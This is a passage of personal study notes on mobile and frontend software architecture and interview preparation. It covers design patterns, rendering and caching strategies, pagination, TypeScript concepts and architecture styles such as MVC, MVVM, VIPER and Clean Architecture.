| Flyweight | Share intrinsic state across many objects | `UICollectionViewCell` reuse — cells are flyweights sharing display templates |
| Proxy | Stand-in for expensive or remote object | `SDWebImage` / Kingfisher — placeholder proxy while image loads from URL |

### Behavioral Patterns (11)

```mermaid
flowchart TD
    subgraph Behavioral["Behavioral — Object Communication"]
        CHAIN["Chain of Responsibility\nPass through handler chain\nMiddleware"]
        COMMAND["Command\nEncapsulate request as object\nUndo/Redo"]
        ITERATOR["Iterator\nSequential access\nfor-in, forEach"]
        MEDIATOR["Mediator\nCentralized communication\nEventBus, NotificationCenter"]
        MEMENTO["Memento\nCapture and restore state\nUndo history"]
        OBSERVER["Observer\nNotify dependents\nCombine, LiveData, Flow"]
        STATE["State\nAlter behavior by state\nPlayer: Playing/Paused/Stopped"]
        STRATEGY["Strategy\nSwap algorithm at runtime\nSort strategy, Auth strategy"]
        TEMPLATE["Template Method\nSkeleton algorithm; subclasses fill in\nBaseViewController.setupUI()"]
        VISITOR["Visitor\nAdd operations without modifying\nAST traversal"]
        INTERPRETER["Interpreter\nDefine grammar for language\nRegex, DSL evaluation"]
    end

    classDef pattern fill:#22c55e,color:#fff
    class CHAIN,COMMAND,ITERATOR,MEDIATOR,MEMENTO,OBSERVER,STATE,STRATEGY,TEMPLATE,VISITOR,INTERPRETER pattern
```

| Pattern | Intent | Mobile Example |
|---|---|---|
| Chain of Responsibility | Pass request through chain until handled | OkHttp interceptors (auth → logging → retry → actual request) |
| Command | Encapsulate request as an object | `UIAction`, undo/redo in text editor, queued offline operations |
| Iterator | Sequential access to a collection | `for user in users`, `AsyncSequence` (Swift), `Flow.collect` (Kotlin) |
| Mediator | Objects communicate through central coordinator | `NotificationCenter`, EventBus, Redux store |
| Memento | Capture state snapshot for later restoration | Undo history, `NSUndoManager`, `savedInstanceState` bundle |
| Observer | Subscribe/notify on state change | `NotificationCenter`, Combine, `LiveData`, `StateFlow` |
| State | Object changes behavior based on internal state | `AVPlayer` state machine (idle/ready/playing/paused/failed) |
| Strategy | Select algorithm at runtime | Different auth strategies, different sort algorithms, different payment methods |
| Template Method | Algorithm skeleton; subclasses implement steps | `BaseViewController` with `setupUI()`, `bindViewModel()` hooks |
| Visitor | Add new operation to existing class hierarchy | Analytics tracker visiting screen nodes, JSON serializer visiting model tree |
| Interpreter | Evaluate sentences in a language | Predicate filtering, regex engine, custom query DSL |

### Code: Strategy Pattern

```typescript
// Strategy Pattern — Authentication
interface AuthStrategy {
  authenticate(credentials: unknown): Promise<AuthToken>;
}

class OAuthStrategy implements AuthStrategy {
  async authenticate(code: string): Promise<AuthToken> {
    const response = await fetch('/auth/oauth', { method: 'POST', body: JSON.stringify({ code }) });
    return response.json();
  }
}

class BiometricStrategy implements AuthStrategy {
  async authenticate(_: unknown): Promise<AuthToken> {
    const verified = await verifyBiometrics();
    if (!verified) throw new Error('Biometric auth failed');
    return retrieveTokenFromKeychain();
  }
}

class AuthContext {
  private strategy: AuthStrategy;

  constructor(strategy: AuthStrategy) {
    this.strategy = strategy;
  }

  setStrategy(strategy: AuthStrategy) {
    this.strategy = strategy;
  }

  login(credentials: unknown) {
    return this.strategy.authenticate(credentials);
  }
}

// Usage — swap strategy at runtime
const auth = new AuthContext(new OAuthStrategy());
await auth.login(oauthCode);

auth.setStrategy(new BiometricStrategy());
await auth.login(null); // no credentials needed — biometric
```

---

## 4. Interview Strategy — Deep Dive

### Framework for System Design Questions

```mermaid
flowchart TD
    HEAR["Hear the question\nDon't start designing immediately"]
    CLARIFY["Clarify (5 min)\nFunctional + non-functional requirements\nEdge cases, constraints, scale"]
    OVERVIEW["High-level overview (5 min)\nComponents, data flow, key decisions\nDraw architecture diagram"]
    DATA["Data Model (5 min)\nEntities, relationships\nStorage choices with justification"]
    DEEP["Deep dive (15 min)\nOne area picked by interviewer\nAlgorithm, caching, real-time, offline"]
    TRADE["Trade-offs (5 min)\nAlternatives considered\nWhy your choice for this context"]

    HEAR --> CLARIFY --> OVERVIEW --> DATA --> DEEP --> TRADE

    classDef step fill:#8b5cf6,color:#fff
    class HEAR,CLARIFY,OVERVIEW,DATA,DEEP,TRADE step
```

### Non-Functional Requirements Checklist

When asked to design a mobile app, always probe:

| Category | Questions to Ask |
|---|---|
| Scale | DAU, peak concurrent users, data volume per user |
| Performance | Max acceptable latency, target frame rate |
| Offline | Must work offline? Sync on reconnect? |
| Real-time | Polling acceptable or need push/WebSocket? |
| Security | Auth method, data sensitivity (PII?), jailbreak/root detection? |
| Accessibility | VoiceOver/TalkBack required? Dynamic text? |
| Battery/Data | Background processing needed? Low-bandwidth markets? |

### Problem Navigation Techniques

| Technique | How to Apply |
|---|---|
| Think aloud | Verbalize trade-offs as you consider them — interviewers prefer this over silent thinking |
| Estimate before designing | "With 10M DAU and 100 events/user/day, that's ~1B events/day — need batching not individual API calls" |
| Draw before coding | Start with boxes-and-arrows diagram, then drill into code |
| Name patterns explicitly | "This is the Observer pattern via Combine — View subscribes to ViewModel's `@Published` property" |
| Acknowledge weaknesses | "My current design has single point of failure in the sync coordinator — here's how I'd address it" |

### Communication Framework (for trade-off questions)

> "I would use [X] because [primary reason]. The trade-off is [downside of X]. An alternative would be [Y] which is better for [scenario], but for our requirements [X] is the right call because [specific reason that fits the constraints]."

Example:
> "I would use cursor-based pagination because our feed is real-time and items are inserted frequently — offset pagination would cause duplicate or missing items. The trade-off is that users can't jump to an arbitrary page, but for an infinite scroll feed that's acceptable. Offset pagination would work if we needed a numbered page control, like a search results page."

### Red Flags in Mobile Interviews

| What NOT to say | What to say instead |
|---|---|
| "I'd store passwords in SharedPreferences / UserDefaults" | "Keychain (iOS) / EncryptedSharedPreferences backed by Keystore (Android)" |
| "I'd load all users in one API call" | "Cursor-based pagination with page size 20, infinite scroll trigger via IntersectionObserver" |
| "I'd update the UI directly from the background thread" | "All UI updates dispatched to main thread — `DispatchQueue.main.async` / `Dispatchers.Main`" |
| "I don't need DI — just new() dependencies" | "DI for testability and loose coupling — Hilt for Android, Swinject or constructor injection for iOS" |
| "I'd use a Singleton for everything shared" | "Scoped DI components — Session scope for auth, Singleton scope for network client" |
| "The app doesn't need offline support" | "At minimum: cache last successful response, show stale-data banner when offline" |

### Estimating for Mobile System Design

| What to estimate | How to approach |
|---|---|
| API call frequency | DAU × actions per session × sessions per day |
| Storage size | users × data_per_user × retention_days |
| Bandwidth | (request_size + response_size) × requests_per_second |
| Battery impact | background_tasks × CPU_ms × battery_drain_model |

---

*Mobile Advanced Topics — Complete Guide | Generated July 2026*


---

<a id="document-007"></a>
## Source: `consolidated_txt\Description-UI Design-Architechture-To be updated.txt`

> Source content follows verbatim. The archived source is the canonical copy.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

UI Strategy Concepts

🔹 Topics Covered:
✅ Web Rendering Strategies (SSR, CSR, SSG, ISR, Partial Pre-Rendering)
✅ Micro Frontends & Webpack Module Federation
✅ Rendering Performance Optimization & React Profiler
✅ State Management & Client-Side Caching
✅ API Response Caching with Expiration Strategies
✅ GraphQL for Reducing Over-Fetching
✅ Rate Limiting & Debouncing API Calls
✅ Cursor vs. Offset Pagination for Efficient Data Fetching

---------------------------------------------------------------------------------------------------------

Web Rendering Strategies (SSR, CSR, SSG, ISR, Partial Pre-Rendering) - Details - https://www.youtube.com/watch?v=i1YlVHr_BGM

1. SSG - Static Site Generation -> Here the page is built at built-time. This has the fastest performance for loading
        the page at client.
2. ISR - Incremental Static Regeneration -> Here the static page is updated on demand without a full rebuild.
3. SSR - Server Side Rendering -> Here the page is generated on each request. It is suitable for dynamic content.
4. CSR - Client Side Rendering -> Here the blank HTML is loaded first. Then fetches the data and compiles the JS on 
        the client side.
5. PPR - Partial Pre-Rendering -> It mixes the pre-rendered and dynamic content on the page.

---------------------------------------------------------------------------------------------------------

* Scaling Strategy - Micro-Frontend Architechture - Details - https://www.youtube.com/watch?v=OmLsV8Dljzo
-> Here the application is splitted into multiple parts (each part is independent and deployble). 
-> Each of the part of the MFE has independent rendering strategies like SSG for the product pages, SSR for checkouts,
    CSR for chats.
-> The key tools for MFE is Module Federation using webpack5 which dynamically loads different micro-frontend applications. 

---------------------------------------------------------------------------------------------------------

Rendering and optimising UI application (using profiler)
-> Use crome dev tool profiler, react dev tool profiler, datadog, Google lighthouse, Webpage test.
-> One of the major drawbacks for UI applications are unwanted re-rendering of components. So in react if the 
    parent component re-renders, all the child components will be re-rendered too. Solution is to memorize the components.
    There is a hook to memorize the components. 
    Ex -> const childMemo = React.memo(Child)
    This will only re-render if only needed.
    Also we can use 'useCallback' which memorize the functions to avoid unnecessary function creation.
    Also we can use 'useMemo' to cache the expensive calculations of a functionn to avoid the recalculations of the function
    at every render.

---------------------------------------------------------------------------------------------------------

Lazy loading -> Here instead of loading at once before rendering we will load the components on demand. This will reduce the 
initial bundle size of the 
application and the application will feel faster.

    Apart from these we can have other strategies to load faster.
    a. Reduce the JS bundle size. The strategy of "TREE SHAKING" to remove unused code + split bundles for faster page loads.
    b. Use spinners on the page to make it more responsive.

    We can also have API optimisation and caching
    -> If the application is making too many network calls. This will slow down the application.
    -> We can use state management + interceptor to reduce the no. of req made to backend by using caching
     (using expiration time or stale time).


---CLIENT----- CALLS CACHE (MOBX/ REDUX) --------------- IF data not present in cache THEN
--------------------------SERVER ----------------------- CALL THE SERVER

    State Management: Caching API data on the client side 
    React Query: Using the useQuery hook for caching and managing data.
    GraphQL: Preventing over-fetching by only requesting needed data fields.
    *Rate Limiting: Using debouncing or throttling to reduce API calls for events like typing.
    Filters and Pagination: Reducing the amount of data sent from the server

---------------------------------------------------------------------------------------------------------

-> Also we can implement RATE LIMITING to reduce no. of calls.

Debounce and Throttle? (Check further)
    Wait until the user stops triggering an event before executing a function. This is helpful which creating search boxes.
    Ex - When we do a search if the user keep on hitting button at a certain speed, the result will trigger asynchronously 
    when user put a delay of 500ms between the keystrokes. This will reduce the no of calls made to backend API.
    This approach is typically used in the UI but can also be implemented at the backend.

---------------------------------------------------------------------------------------------------------

Pagination and Offset - Also when getting the data from APIS, offset can be used. Offset helps in retrieveing a portion
 of the data. This approach of pagination offers a good response experience but has some cons too - like if 
 we are representing data in latest to oldest order and a new data has come then it might not show up (as the DATA IS SHIFTED)
 in the current context until a new refresh on the page is done.

Pagination with Cursor (for stable pagination window) - This approach of pagination will take a point in the data set, 
 either by some id or by using a timestamp. Now the pagination will be done with reference to that point (or cursor).
 Ex - Select next of 10 records since <TIMESTAMP>.
 So if we add or delete a record from the record set it will not impact the result set shown on the screen.
 This also reduces the load on the DB as the query jumps to the data set without unwanted iterations through whole data set.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Front-End design concepts (Populate details for each topic - Enhance with additional details)
----------------------------

Micro-frontends
    The concept of Micro-frontends is introduced as a way to scale monolithic front-end applications by splitting
    them into independent, deployable parts. This allows different teams to work on different parts of the 
    application using various technologies. 
    Module Federation is mentioned as a popular way to achieve this.
    We can achieve it using - 
    1. Iframe
    2. Web components
    3. Module Federation (in React)
    4. MicroApps/ Route Based.

Communication Protocols
    The video explains different ways for a client to communicate with a server [07:30]:
    a. Long Polling: The client requests data and waits for a response from the server, which only sends data when it's ready 
        or a timeout occurs.
    b. WebSockets: A persistent, bi-directional connection between the client and server for real-time communication [10:32].
    c. Server-Sent Events (SSE): A one-way communication where the server can push multiple updates to the client after a 
        single request.

Availability, Accessibility, and Consistency
    a. Availability: The video discusses how to ensure an application remains partially functional even when the server is 
        offline, primarily through the use of Service Workers to cache resources [12:47].
    b. Accessibility: The importance of making applications accessible to all users is highlighted, including supporting
        different languages, screen sizes, and features like keyboard navigation and screen readers [15:59].
    c. Consistency: A Design System is presented as a central source of truth for all design and development, ensuring a 
        uniform user interface and experience across different platforms [19:37].
    d. Logging and monitoring: These are very important. We have the error logging, user tracking, user activity, feature 
        usage, Infra/ Capability monitoring. 

Other Concepts
    a. Findability and Trust (SEO): The video covers Search Engine Optimization to attract users, distinguishing between 
        on-page and off-page optimization [25:04].
    b. Error Handling and Monitoring: It emphasizes tracking user activity, logging errors, and managing capacity to ensure 
        a smooth user experience [31:06].
    c. Caching: This involves storing frequently accessed data closer to the user to reduce server requests and improve 
        performance [33:44].
    d. Security: Measures such as rate limiting, CORS, and protecting against XSS are discussed to prevent malicious 
        attacks [38:16].
    e. Performance Optimization: The video mentions techniques like asset optimization, using CDNs, and prefetching content 
        to speed up page load times [43:09].
    f. Testing: It concludes with the importance of various testing types: Unit testing, Integration testing, and End-to-end 
        testing [50:11].


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

QUESTION 1

System design from Insta videos (Populate details for each topic - Enhance with additional details)

-----------------------------------

Questions - 

1. Cookies vs. Local Storage vs. Session Storage
    Cookies: Have a 4KB limit, are used for authentication, and are accessible by both the server and client.
    Local Storage: Has a higher size limit, persists indefinitely, and is ideal for storing application state like user settings.
    Session Storage: Data is deleted when the browser tab is closed, making it useful for temporary data like form inputs.

2. Front-end Application Optimizations
    For a new application, consider the following optimizations:
    Polyfilling: Adds modern JavaScript features for older browsers.
    Compression: Reduces the size of the JavaScript bundle to decrease network payload.
    Minification & Uglification: Makes code smaller by removing unnecessary characters.
    Source Maps: Helps with debugging by mapping minified code back to the original source.
    Code Splitting & Tree Shaking: Ensures only essential JavaScript is loaded initially.

3. Optimizing Large Image Assets
    To optimize large images in an application, you can:
    Sizing & Compression: Use the minimum required dimensions and reduce file size.
    Format: Use efficient formats like WebP.
    CDN: Utilize a Content Delivery Network for faster delivery and caching.
    Lazy Loading (Load on scroll of Webpage-): Load images only as the user scrolls.
    srcset Attribute: Serve different image sizes based on the user's device.

4. Managing Code Quality
    In large applications, code quality is managed using:
    Linters: Tools like Prettier and ESLint enforce consistent code style.
    Tests: Unit and E2E tests ensure code functionality.
    Scans: Dependency and accessibility scans check for vulnerabilities and ensure accessibility.
    Performance Monitoring: Tools like Lighthouse track core web vitals.

5. Cross-Site Scripting (XSS) Attacks
    An XSS attack involves an attacker injecting malicious JavaScript code into an application. 
    You can prevent this by sanitizing all user inputs and avoiding the direct rendering of HTML 
    or JavaScript from the backend.

6. How a CDN Works
    A Content Delivery Network (CDN) is a global network of servers that caches website assets. When 
    a user requests an asset, the CDN routes them to the nearest server, reducing latency and speeding 
    up load times.

7. Micro-frontends
    Micro-frontends split a monolithic front-end application into multiple independent applications. 
    This approach is suitable for large organizations with many engineers, as it helps avoid deployment 
    bottlenecks, though it adds significant complexity to the setup.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

QUESTION 2

This video, "Frontend Interview Questions 2025 (Part 3)," covers several key front-end development concepts in 
an interview-style discussion. (Populate details for each topic - Enhance with additional details)

Critical CSS
    Critical CSS is the minimal set of styles needed to render the content that is visible to the user 
    without scrolling, known as the "above the fold" content [00:15]. The video explains that extracting this CSS,
    often with a webpack plugin using a headless browser, can significantly improve web performance [00:44].

ARIA Attributes
    The video highlights that while it's best practice to use semantic HTML, ARIA (Accessible Rich Internet Applications) 
    attributes should be used for non-semantic elements (like div or span) to improve accessibility when semantic tags
    cannot be used due to design constraints [01:58].

Script Tag Attributes: defer and async defer: 
    This attribute downloads a script in the background and executes it just before the DOMContentLoaded event 
    fires [02:57].

async: 
    This attribute downloads and executes a script as soon as possible without waiting for the HTML to be fully 
    parsed [03:12].
    The primary purpose of both attributes is to prevent scripts from blocking the critical rendering path, thus improving 
    page load performance [03:38].

ES6 Imports
The video differentiates between two types of ES6 imports [04:03]:
Normal Imports: These are static, interpreted at build time, and enable features like tree shaking 
and TypeScript type inference.
Dynamic Imports: These are treated like function calls, enabling lazy loading of components or 
modules based on user actions, which improves initial load time.

Core Web Vitals: CLS
CLS (Cumulative Layout Shift) is a Core Web Vital that measures unexpected layout shifts that happen as a
 page loads [05:23]. To fix a poor CLS score, the video suggests solutions like adding fixed width and height
  attributes to images and optimizing font loading [06:03].

Essential vs. Derived State
The video concludes by explaining the difference between essential and derived state in an application [07:10].
Essential State: This state changes independently, typically from user interactions or data fetching (e.g., items
 added to a shopping cart).
Derived State: This state can be calculated from the essential state (e.g., the total price of items in the cart).

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

QUESTION 3

This video, titled "Frontend Interview Questions 2025 (Part 3)," presents a mock senior frontend interview 
covering several key web development concepts.
(Populate details for each topic - Enhance with additional details)

Critical CSS
    Critical CSS refers to the styles needed to render the content that is visible to the user 
    "above the fold" [00:23]. The video explains that using a headless browser via a tool like a Webpack 
    plugin can extract these essential styles to improve initial page load performance [00:44].

Accessibility
    The video highlights the importance of semantic HTML but notes that ARIA attributes can be used to add 
    accessibility roles to non-semantic elements like <div> when design constraints prevent using semantic tags [02:06].

Script Loading: defer vs. async
    defer: Downloads a script in the background and executes it right before the DOMContentLoaded event [02:57].

    async: Downloads and executes a script as soon as possible without waiting for the HTML to be fully parsed [03:12].
    Both attributes are used to prevent scripts from blocking the browser's critical rendering path, thus 
    improving performance [03:38].

ES6 Imports
The video differentiates between two types of ES6 imports:
    - Static Imports: These are interpreted at build time and enable features like tree shaking and TypeScript type inference.
    - Dynamic Imports: These allow for lazy loading of components or modules on demand, which improves initial load times.

Core Web Vitals: CLS
    CLS (Cumulative Layout Shift) is a metric that measures unexpected shifting of page content as it loads [05:23]. 
    The video suggests that adding width and height attributes to images and optimizing font loading are key solutions
    to fix a poor CLS score [06:09].

State Management
    The video concludes by explaining the difference between essential state (independent state from user interactions or 
    data fetching) and derived state (state that is computed from other state variables, like a cart's total price) [07:10].


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

QUESTION 4 

This video provides an overview of senior TypeScript interview questions. The topics covered are:
(Populate details for each topic - Enhance with additional details)

Generic Functions
    A generic function is a way to create type-flexible code without using the any type, allowing a function 
    to work with different data types [00:06].

as const and const
    The as const assertion in TypeScript makes an object and all its nested properties immutable at compile time. 
    In contrast, a standard const only prevents the variable from being reassigned, but its properties can still be modified.

private Access Modifier
    The private access modifier restricts a class variable or method to be accessible only from within that class, 
    helping to enforce the principle of interface segregation [04:34].

Decorators
Decorators are functions that add shared functionality to classes or methods by wrapping them with additional code. 
This pattern promotes composition over inheritance and is common in frameworks like Next.js and Angular [06:05].

type vs. interface
A key difference is that interfaces can be merged at build time, while types must be unique [08:16]. Types are recommended 
for defining domain entities, while interfaces are suitable for auxiliary shapes like component props or function inputs.

Type Guard
A type guard is a function that helps narrow down a union type to a specific subtype, allowing you to perform type-specific 
operations [09:51].

Structural vs. Nominal Typing
TypeScript uses structural typing, where two objects are considered the same type if they have the same properties [11:11]. 
This differs from nominal typing, where types must have the same explicit signature or class to be considered the same.


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

(New Notes Needed)
The video explains the Backend for Frontend (BFF) pattern, a specialized service layer that sits between an
application and its backend services [01:42]. This pattern is designed to solve the challenges that arise when 
a single general-purpose API tries to serve multiple types of clients, such as mobile, web, and IoT devices.

Key Concepts
Single API Challenge: The video explains that using a single API for all clients becomes problematic as different clients 
have unique needs [00:24]. For example, mobile devices need less data, while web apps might require more detailed 
information and different formatting [00:32]. This can also create development bottlenecks [01:17].

BFF Solution: The BFF pattern gives each client its own dedicated backend service [01:42]. This allows the backend 
to be specifically tailored to the client's needs, simplifying front-end development and optimizing for performance 
and security [02:09].

Core Benefits
Optimized Data Delivery: Each BFF can aggregate and format data from various microservices in the most efficient 
way for its specific client [02:29].

Simplified Front-End Development: Front-end teams only need to interact with their dedicated BFF, which handles 
all the complexities of the core backend services [02:44].

Independent Scaling: Each BFF can be updated or scaled independently without affecting other clients [05:03].

Netflix as an Example
The video uses Netflix's architecture as a prime example of the BFF pattern [02:50]. Netflix uses a separate 
backend for each client type (Android, iOS, web, TV) to meet the unique requirements of each platform [02:57].

Implementation Approaches
The video concludes by discussing two ways to implement the BFF pattern [05:10]:

Dedicated BFFs: A separate BFF for each client, which is often preferred when different teams manage the applications [05:17].

Shared BFF: A single BFF for multiple user interfaces, which can simplify development but may become overloaded
 with responsibilities [05:24].

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

APPROACH TO GET THE REQUIREMENTS

 This video provides a comprehensive guide to front-end system design interviews, focusing on a framework 
 called "RADIO" to structure the process [00:04]. The framework breaks down the interview into the following 
 sections:

1. Requirements
    The first step is to clarify both functional and non-functional requirements. Using the example of designing
    a Facebook news feed, functional requirements would include displaying feed items and supporting infinite 
    scroll. Non-functional requirements would cover aspects like mobile compatibility, offline support, accessibility, 
    internationalization, and performance [05:06].

2. Architecture
    This section focuses on designing the high-level architecture. It involves sketching a simple UI and outlining the 
    component architecture, such as the relationship between the client, API, controller, data model, and view layers. 
    The video recommends using the MVC (Model-View-Controller) design pattern for its clear separation of concerns [11:46].

3. Data Model & API Model
    This part of the interview involves designing the client-side data models and the API.

    - Data Model: You should define data types for the application, user, and feed items, considering elements 
    like server-driven UI and rich text content.

    - API Model: The discussion covers HTTP protocols (HTTP/1 vs. HTTP/2) and various API communication styles like 
    polling, GraphQL, WebSockets, and Server-Sent Events. For the news feed example, GraphQL is recommended [17:47].

4. Optimizations and Performance
    This is the largest part of the interview, covering various optimization techniques.

    - Network Performance: Techniques include using HTTP/2, compressing headers, caching, batching requests, optimizing
    images, and bundle splitting.

    - Rendering Performance: This includes ensuring mobile-friendliness, handling different loading states, considering 
    server-side rendering, preloading resources, tree shaking, and using virtualization for long lists.

5.Accessibility & Security: The video also touches on important topics like using ARIA roles for accessibility 
    and implementing measures like CORS, rate limiting, and sanitizing user input to prevent XSS attacks for security.

---------------------------------------------------------------------------------------------------------
=========================================================================================================  

* Front-end Architechture (Re-Check)

    This video provides a detailed overview of various front-end architecture patterns, discussing their benefits,
    drawbacks, and suitable use cases. The speaker begins by defining front-end architecture, highlighting that 
    its purpose is to create flexible, testable, and scalable applications, not just to organize files.

Foundational Patterns

    MVC (Model-View-Controller): A foundational pattern that separates an application into three layers: Model 
    (data), View (UI), and Controller (the bridge between them). The video discusses its workflow and 
    limitations, such as the "fat controller" problem.

Web MVC - > 
    Model (Data Store - Redux, Vuex, Pinia)
    View (UI components - React, Vue Components)
    Controllers (Hooks, composables)  

MVP (Model-View-Presenter): An evolution of MVC where the presenter handles all logic, making the view a 
    passive UI layer to improve testability and structure.

MVVM (Model-View-ViewModel): This pattern introduces the ViewModel layer for UI-related logic and uses
    two-way data binding, making it suitable for applications with complex UI interactions.

Advanced Patterns
    Hierarchical MVC (HMVC): A scalable extension of MVC that breaks a large application into smaller, 
    independent MVC units, ideal for large-scale projects.

    MVVMC (Model-View-ViewModel-Coordinator): Extends MVVM with a "Coordinator" layer to specifically 
    manage navigation and screen transitions.

    Viper (View-Interactor-Presenter-Entity-Router): Primarily for mobile development, this pattern 
    offers a highly structured approach with each component having a single, clear responsibility.

Modern Architectural Styles
    Clean Architecture: Organizes software into concentric layers with dependencies pointing inward, ensuring 
    that core business logic is independent of frameworks, databases, and the UI.

    Hexagonal Architecture: Also known as Ports and Adapters, this pattern uses clear contracts for interactions,
    making it useful for systems with multiple distributed parts.

    Screaming Architecture: Suggests that a codebase's structure should be organized around business domains and 
    features, not technical details.

    Vertical Slices: A feature-based approach where each "slice" is a self-contained feature, containing its own 
    logic, data, and UI components, which enhances modularity and is good for large teams.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Thick Vs Thin clients

    Thin Client - Keeps most of the processing on the Server Side. Client mainly handles display and user interactions.
        Ex - traditional multi-page application (MPA), Static websites

    Thick Client (Fat Client) - Performs significant data processing and logic execution on the client side, reducing server
        work load.
        Ex - Single page application, Online-first application, Desktop like web apps (ex - Google Docs)

---------------------------------------------------------------------------------------------------------

MVC - Pros and Cons 
    Pros - 
        a. Easy to understand.
        b. Easy to develop and maintain.

    Cons - 
        a. Problem of fat Controllers.
        b. The view layer has more logic than it should.
        c. It was introduced in 1979 and more suitable for classic web application. It is not that suitable 
        for modern application.

    Hierarchical MVC -
    Generic MVC is good for small application and not for big application. Solution of this is Hierarchical MVC. 
    Here the controller tries to fix its scalability issue. Here we have more than one controller which forms 
    its own MVC combination.

    Pros - 
        1. Modularity - Here we have multiple modules
        2. Code-Reuse - Modular nature promotes code re-use.

    Cons - 
        1. Stepper learning curve.
        2. Inconsistent across modules.

    Use - Large scale application, 
    application which needs different team.
---------------------------------------------------------------------------------------------------------

Fat Controller Problem
    MVC is not suited for complex web application as it contains too many moving parts.
    In MVC if include additional features like caching it would increase load on the controller.
    It is good for small to medium size application.

---------------------------------------------------------------------------------------------------------

MVP (Model view presenter)
    - MVP solves the major problem with MVC (View contains more logic than it should)
    - Unlike MVC in MVP the view layer does not get updates from the Model directly.
    - In MVC the view always observes the data update. We need to add the observer logic to the 
    view layer, making it complex.
    - In MVP the view layer receives data udpate from the presenter and remains a pure UI layer.

Types of MVP 
    a. Supervisor Controller - More like MVC. Here view handles some logic on its own.
    Supervisor Controller - 
        Pros - 
            Less delegation code since the view handles some task directly.
            Faster development. Reduces unnecessary redirections.

        Cons - 
            Hard to test and maintain

        Good for scenarios where view logic is minimal

    b. Passive view - Here all logic is handled by presenter.
    Passive View -
        Pros -
            Strong boundries between view, presenter and model
            The view is purely passive, and the presenter contains all logic, making it easier to test.

        Cons - 
            Requires more code to handle basic UI task.
            Overhead in cases where a simple View-Model interaction would suffice.

        Good for complex UI, Logic-heavy application.

    Pros and Cons         
        Pros    
            Layer Seperation - The presentation layer contains no logic or contains user interface logic.
            Testibility - A view free of observability logic (business logic) can be tested as a pure UI.
        Cons
            Fat Presenter - The presenter can become unmanagable.
            Inexpressiveness - MVP does not offer a suitable place for synchronization logic

---------------------------------------------------------------------------------------------------------

MVVM (Model View View-Model) - It seperates the business logic from view logic

    - Business Logic - Like change username, make a transaction, remove an item from list.
    - View Logic - Close/open modal, disable button, update download status.

    It has three parts -
    Model - Connected with data store
    View - Related to UI
    View-Model - Seperates view logic from business logic

    Example - Vue.js
    Here two-way binding is implemented. When changes happen in view-model changes happen in view. 
    Similarly when view is changed the model is updated too.

    - Many views can share a single view-model.
    - It is suitable for application with complex UI.

---------------------------------------------------------------------------------------------------------

* Model View View-Model Coordinator (MVVM-C)-
    It is MVVM with Coordinator. It is a module responsible for screen transitions and navigation flow. It adds the navigation logic.

    Pros - 
        Seperation of concern.
        testability.

    Cons - 
        completely 

---------------------------------------------------------------------------------------------------------

View Interactor Presenter Entity Router (VIPER) 

        Router
            |
View -> Presenter <-> Interator <-> Entity

    View - Interacts with presenter. It is a passive view.
    Presenter - Prepares data for the view. It sends requests to the Interactor.
    Router - It handles navigation between screens. It interacts with Presenter.
    Interactor - It is the business logic. Fetches data from entity. Requests data from backend.
    Entity - Data model layer. Contains only data no business logic.

    Dependency Inversion in VIPER - Here view depends on Presenter,, presenter depends on interactor, and interactor depends on entity.

    One good thing about this architecture is interactor can be partitioned into services and entity in entities needed.

    Pros - 
        Better seperation of concern.
        Scales well

    Cons - 
        More boilerplate. Write vast amount of interfaces for class with minimal responsibilities.

---------------------------------------------------------------------------------------------------------

Clean Architecture

    | Top - Frameworks and Drivers  |  Database, External Interfaces, UI
    | Interface Adapters            |  Controllers, Presenters, Gateways
    | Application Business Logic    |  Use Cases
    | Base - Core business logic    |  Entities

    - Entities - Represent business logic of domain. They are rarely modified. They can be objects with methods or simply 
    a set of data structurs and functions.
    - Use cases - Define application specific business rules. It controls the flow of data to and from the entities.
    - Interface adapters - Adapt input to use cases and outputs to external interfaces.
    - Frameworks and drivers - Represents the user interface and external dependencies such as database.

    Two principles of Clean Architecture - 
        1. Seperation by diving the software into layers - The entity and external interface layers are mandatory, other 
        layers can be discarded if not needed. Additional layers can also be added if needed.
        2. The dependency rule - The outer layers depends on inner layer and not vice versa. Nothing in inner layers knows about outer layer.

    Local first application -
        Indexed DB, UI
        -> API, UI adapters
        -> Use cases
        -> Store

    Pros -
    1. Highly testable
    2. DB independent - Decoupled
    3. UI independent - Isolated

    Cons - 
    1. Higher barrier of entry
    2. Increased complexity

---------------------------------------------------------------------------------------------------------

Hexagonal Architechture
    It makes distributed development easier. Different teams develop code and test it with mocks.

    Core Layer - Business Logic
    Above Layer - Input outputs (Input port, API, Output ports)

    Connected are the Driving side - 
        Team A - UI, console, test script 
        Team B - DB, Message Queue, HTTP

    Features - 
        Distributed development
        Contract Programming - Here the contracts are placed to set clear expectation for interaction 
        between domain core and adapters. We enforce contracts with response validators and integration test.

    Use - 
        Full stack development.
        Multiple interface - When your app interacts with various interfaces (Rest AAPI, Gtraph QL, etc)
        Rich web application - 

    Not to use -
        Simple application
        Small team/ project


    Clean Architecture VS Hexagonal Architechture

        Clean Architechture - 
        1. Seperation into layers - Entity, Use case (Business Logic), Controllers, Infrastructure.
        It is good when the application focus on layer seperation within a single application.

        Hexagonal Architechture -
        1. Seperation between domain logic and infrastructure adapters.
        It is suitable when the system involves multiple distributed parts (Application, services, 
        or interfaces) interacting with central core domain logic.

---------------------------------------------------------------------------------------------------------

Screaming Architechture
    The idea is - The architecture should be immediately recognizable when lookiing at top-level structure.
    
    The idea is the top-level design should highlight about the business rather than technial design.

    Alignment to the architecture
        Pages 
            Books
            UserProfile
            Cart

    Non-Alignment to the architecture
        React Components
        Http
        LocalStorage

    Priority on business structure 

---------------------------------------------------------------------------------------------------------

Vertical Slices (Its not an architechture but an implementation approach)
    Let us discuss on clean Architechture. It describes how to seperate layers. But it does not mention 
    how to organise features in these layers.

    Vertical slices - It promotes a feature based approach. Where each feature is a business case.

    Ex - In clean architecture we can have vertical slices 
    Features  
        - FeatureEntities
        - FeatureUseCases
        - FeatureControllers
        - FeatureViews

    Vertical Slicing in MVP
    
    Ex - Classic MVP can be sliced into (Once slice per feature) -
        Create TODO slice
        Delete TODO slice
        Update TODO slice
    
    Pros -
        Better code organization
        Easy to work on by many teams

    Cons - 
        Potential for over-engineering
        Inconsistencies

    Use - 
        Large-scale application
